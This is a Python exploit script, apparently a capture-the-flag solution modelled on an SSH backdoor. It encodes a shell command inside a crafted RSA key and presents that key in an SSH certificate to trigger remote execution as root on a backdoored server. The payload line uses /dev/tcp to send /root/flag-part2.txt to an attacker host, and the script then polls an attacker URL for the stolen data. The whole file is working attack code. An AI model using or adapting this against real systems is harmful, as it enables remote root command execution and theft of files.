#!/usr/bin/env python3
import datetime
import io
import re
import struct
import sys
import time
import urllib.request

import gmpy2
import paramiko
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives.serialization import (
    Encoding,
    NoEncryption,
    PrivateFormat,
    SSHCertificateBuilder,
    SSHCertificateType,
)

BACKDOOR_FLAG = "SSM{based_0n_4_Tru3_St0ry}"
INIT_HANDLE = 0x34868DBD
ATTACKER_URL = "http://attacker:8000/collect"


def create_chosen_key(command):
    cmd_cstr = f"{command}\0"
    cmd_enc = bytes(x ^ 0x41 for x in cmd_cstr.encode())
    cmd_enc = BACKDOOR_FLAG.encode() + cmd_enc
    n_bytes = struct.pack("<III", 0x13371337, INIT_HANDLE, len(cmd_enc) ^ 0x41414141) + cmd_enc
    n_bytes = n_bytes.ljust(256, b"\0")
    target_n = int.from_bytes(n_bytes, "big")
    p = 3
    start_q = target_n // p
    q = int(gmpy2.next_prime(start_q))
    e = 0x10001

    phi = (p - 1) * (q - 1)
    d = pow(e, -1, phi)
    assert (e * d) % phi == 1
    return rsa.RSAPrivateNumbers(
        p,
        q,
        d,
        rsa.rsa_crt_dmp1(d, p),
        rsa.rsa_crt_dmq1(d, q),
        rsa.rsa_crt_iqmp(p, q),
        rsa.RSAPublicNumbers(e, p * q),
    ).private_key()


def create_certificate(private_key):
    valid_after = datetime.datetime(1970, 1, 1, tzinfo=datetime.timezone.utc).timestamp()
    valid_before = datetime.datetime(2035, 1, 1, tzinfo=datetime.timezone.utc).timestamp()
    builder = (
        SSHCertificateBuilder()
        .public_key(private_key.public_key())
        .type(SSHCertificateType.USER)
        .valid_before(valid_before)
        .valid_after(valid_after)
        .valid_for_all_principals()
    )
    return builder.sign(private_key)


def convert_cert_to_openssh(private_key, signed_cert):
    signed_cert_pub = signed_cert.public_bytes().decode()
    private_key_pem = private_key.private_bytes(
        encoding=Encoding.PEM,
        format=PrivateFormat.OpenSSH,
        encryption_algorithm=NoEncryption(),
    ).decode()
    key_file = io.StringIO(private_key_pem)
    openssh_key = paramiko.RSAKey.from_private_key(key_file)
    openssh_key.load_certificate(signed_cert_pub)
    return openssh_key


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "target"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 22
    payload = '/bin/bash -c "cat /root/flag-part2.txt > /dev/tcp/attacker/8000"'
    private_key = create_chosen_key(payload)
    signed_cert = create_certificate(private_key)
    openssh_key = convert_cert_to_openssh(private_key, signed_cert)

    sshclient = paramiko.SSHClient()
    sshclient.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        sshclient.connect(
            hostname=host,
            username="root",
            pkey=openssh_key,
            port=port,
            timeout=10,
            banner_timeout=10,
            auth_timeout=10,
        )
    except paramiko.ssh_exception.AuthenticationException:
        pass
    finally:
        sshclient.close()

    for _ in range(10):
        captured = urllib.request.urlopen(ATTACKER_URL, timeout=3).read().decode()
        match = re.search(r"SSM\{[^}\r\n]*\}", captured)
        if match:
            print(match.group())
            return
        time.sleep(1)
    raise RuntimeError("flag not captured by attacker sidecar")


if __name__ == "__main__":
    main()
